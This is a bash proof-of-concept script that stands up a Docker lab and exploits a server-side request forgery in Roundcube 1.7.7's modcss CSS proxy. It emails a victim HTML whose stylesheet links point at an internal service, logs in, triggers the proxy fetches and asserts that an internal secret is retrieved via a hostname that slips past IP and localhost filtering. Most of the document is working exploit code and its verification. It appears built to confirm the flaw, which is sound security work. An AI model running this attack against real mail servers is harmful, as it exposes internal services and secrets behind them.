#!/usr/bin/env bash
set -euo pipefail

WORK=$(mktemp -d /tmp/roundcube-modcss-ssrf-XXXXXX)
NET=roundcube-ssrf-proofnet
INTERNAL=roundcube-ssrf-internal
MAIL=roundcube-ssrf-mail
RC=roundcube-ssrf-rc
TARGET_IP=172.31.2.11
RC_PORT=39635
SMTP_PORT=3828
LOGDIR="$WORK/logs"
mkdir -p "$LOGDIR"
: > "$LOGDIR/requests.log"

cleanup() {
  docker rm -f "$RC" "$MAIL" "$INTERNAL" >/dev/null 2>&1 || true
  docker network rm "$NET" >/dev/null 2>&1 || true
  rm -rf "$WORK"
}

cat > "$WORK/internal_server.py" <<'PY'
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import time


class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        line = (
            f"{time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())} "
            f"GET {self.path} from={self.client_address[0]} "
            f"host={self.headers.get('Host')} ua={self.headers.get('User-Agent')}\n"
        )
        with open('/logs/requests.log', 'a', encoding='utf-8') as handle:
            handle.write(line)

        if self.path.startswith('/internal/style.css'):
            status = 200
            ctype = 'text/css'
            body = b"# internal-service-marker\np { color: rgb(1, 2, 3); }\n"
        else:
            status = 200
            ctype = 'text/plain'
            body = b"INTERNAL_SECRET_TOKEN=topsecret\n"

        self.send_response(status)
        self.send_header('Content-Type', ctype)
        self.send_header('Content-Length', str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, fmt, *args):
        pass


ThreadingHTTPServer(('0.0.0.0', 8080), Handler).serve_forever()
PY

trap cleanup EXIT

echo "=== IMAGES"
for image in roundcube/roundcubemail:1.7.7-apache greenmail/standalone:2.1.18 python:3.12-alpine; do
  docker image inspect "$image" --format 'image={{.RepoTags}} digest={{index .RepoDigests 0}} id={{.Id}} created={{.Created}}'
done

echo "=== START LAB"
docker network create "$NET" >/dev/null
docker run -d --name "$INTERNAL" --network "$NET" --network-alias newsletter.attacker.test \
  -v "$WORK/internal_server.py:/srv/internal_server.py:ro" \
  -v "$LOGDIR:/logs" python:3.12-alpine python /srv/internal_server.py >/dev/null
docker run -d --name "$MAIL" --network "$NET" -p "127.0.0.1:${SMTP_PORT}:3025" \
  greenmail/standalone:2.1.18 >/dev/null
docker run -d --name "$RC" --network "$NET" -p "${TARGET_IP}:${RC_PORT}:80" \
  -e ROUNDCUBEMAIL_DEFAULT_HOST="$MAIL" -e ROUNDCUBEMAIL_DEFAULT_PORT=3143 \
  -e ROUNDCUBEMAIL_SMTP_SERVER="$MAIL" -e ROUNDCUBEMAIL_SMTP_PORT=3025 \
  roundcube/roundcubemail:1.7.7-apache >/dev/null

for attempt in $(seq 1 60); do
  if [ "$(curl -s -o /dev/null -w '%{http_code}' "http://${TARGET_IP}:${RC_PORT}/" || true)" = "200" ]; then
    break
  fi
  sleep 1
done

INTERNAL_IP=$(docker inspect "$INTERNAL" --format '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}')
RC_IP=$(docker inspect "$RC" --format '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}')
echo "internal_container_ip=${INTERNAL_IP}"
echo "roundcube_container_ip=${RC_IP}"
echo "dns_from_roundcube=$(docker exec "$RC" getent hosts newsletter.attacker.test | awk '{print $1}')"
echo "vulnerable_modcss_config=$(docker exec "$RC" grep -n 'private const MAX_SIZE' /var/www/html/program/actions/utils/modcss.php)"

echo "=== SEND MAIL AND TRIGGER"
RC_URL="http://${TARGET_IP}:${RC_PORT}" SMTP_PORT="$SMTP_PORT" INTERNAL_IP="$INTERNAL_IP" RC_IP="$RC_IP" python3 - <<'PY'
import os
import re
import smtplib
import time
from email.message import EmailMessage

import requests

rc_url = os.environ['RC_URL']
smtp_port = int(os.environ['SMTP_PORT'])
internal_ip = os.environ['INTERNAL_IP']
rc_ip = os.environ['RC_IP']

message = EmailMessage()
message['From'] = 'attacker@example.com'
message['To'] = 'victim@localhost'
message['Subject'] = 'Roundcube CSS proxy internal fetch proof'
message.set_content('plain text body')
html = f'''<html><body><p>Hello victim</p>
<link rel="stylesheet" href="http://{internal_ip}:8080/internal/literal-ip.css">
<link rel="stylesheet" href="http://localhost:8080/internal/localhost.css">
<link rel="stylesheet" href="http://newsletter.attacker.test:8080/internal/style.css">
<link rel="stylesheet" href="http://newsletter.attacker.test:8080/internal/plain-secret">
</body></html>'''
message.add_alternative(html, subtype='html')

with smtplib.SMTP('127.0.0.1', smtp_port, timeout=10) as smtp:
    smtp.send_message(message)
print('smtp_sent=yes')
time.sleep(1)

session = requests.Session()
login_page = session.get(rc_url + '/', timeout=10)
token = re.search(r'name="_token" value="([^"]+)"', login_page.text).group(1)
login_response = session.post(
    rc_url + '/?_task=login',
    data={
        '_token': token,
        '_task': 'login',
        '_action': 'login',
        '_timezone': 'UTC',
        '_url': '',
        '_user': 'victim@localhost',
        '_pass': 'pass',
    },
    timeout=10,
    allow_redirects=True,
)
print(f'roundcube_login_status={login_response.status_code}')
assert '?_task=mail' in login_response.url, login_response.url

for attempt in range(10):
    show = session.get(
        rc_url + '/?_task=mail&_action=show&_uid=1&_mbox=INBOX&_safe=1',
        timeout=10,
    )
    if re.search(r'href="([^"]*_action=modcss[^"]*)"', show.text):
        break
    time.sleep(1)
else:
    raise SystemExit('no modcss link in rendered message')

print(f'show_status={show.status_code} show_has_message={("Hello victim" in show.text)}')
links = re.findall(r'<link[^>]+>', show.text)
for link in links:
    print('rendered_link=' + link)

assert f'http://{internal_ip}:8080/internal/literal-ip.css' in show.text, 'literal IP was unexpectedly proxied'
assert 'http://localhost:8080/internal/localhost.css' in show.text, 'localhost was unexpectedly proxied'
modcss_hrefs = re.findall(r'href="([^"]*_action=modcss[^"]*)"', show.text)
assert len(modcss_hrefs) == 2, modcss_hrefs
print('modcss_link_count=' + str(len(modcss_hrefs)))

for raw_href in modcss_hrefs:
    href = raw_href.replace('&amp;', '&')
    response = session.get(rc_url + href, timeout=15)
    body = response.text.strip().replace('\n', ' ')
    print(
        f'modcss_fetch path={href.split("_u=")[1].split("&")[0]} '
        f'status={response.status_code} content_type={response.headers.get("Content-Type")} '
        f'body={body[:160]!r}'
    )
    if 'internal-service-marker' in body:
        assert response.status_code == 200
    else:
        assert response.status_code == 404

print('literal_and_localhost_proxied=no')
PY

echo "=== INTERNAL SERVICE REQUEST LOG"
cat "$LOGDIR/requests.log"
echo "=== CHECKS"
LOGDIR="$LOGDIR" RC_IP="$RC_IP" python3 - <<'PY'
import os
from pathlib import Path

rc_ip = os.environ['RC_IP']
log = Path(os.environ['LOGDIR']) / 'requests.log'
lines = [line for line in log.read_text().splitlines() if line.strip()]
assert len(lines) == 2, lines
assert any('GET /internal/style.css' in line and f'from={rc_ip} ' in line and 'ua=GuzzleHttp/7' in line for line in lines), lines
assert any('GET /internal/plain-secret' in line and f'from={rc_ip} ' in line and 'ua=GuzzleHttp/7' in line for line in lines), lines
assert not any('/internal/literal-ip.css' in line for line in lines), lines
assert not any('/internal/localhost.css' in line for line in lines), lines
print('internal_requests_only_for_dns_hostname=yes')
print('internal_request_count=' + str(len(lines)))
PY

echo "=== BEFORE CLEANUP LISTENERS"
ss -ltn | grep -E ":(${RC_PORT}|${SMTP_PORT}) " || true
if ss -ltn | grep -q ':8080 '; then
  echo 'host_port_8080_listening=yes'
  exit 1
else
  echo 'host_port_8080_listening=no'
fi

cleanup
trap - EXIT

echo "=== CLEANUP VERIFICATION"
if docker ps -a --format '{{.Names}}' | grep -qE "^(${RC}|${MAIL}|${INTERNAL})$"; then
  echo 'containers_remaining=yes'
  exit 1
else
  echo 'containers_remaining=no'
fi
if docker network ls --format '{{.Name}}' | grep -q "^${NET}$"; then
  echo 'network_remaining=yes'
  exit 1
else
  echo 'network_remaining=no'
fi
if ss -ltn | grep -qE ":(${RC_PORT}|${SMTP_PORT}) "; then
  echo 'ports_closed=no'
  exit 1
else
  echo 'ports_closed=yes'
fi
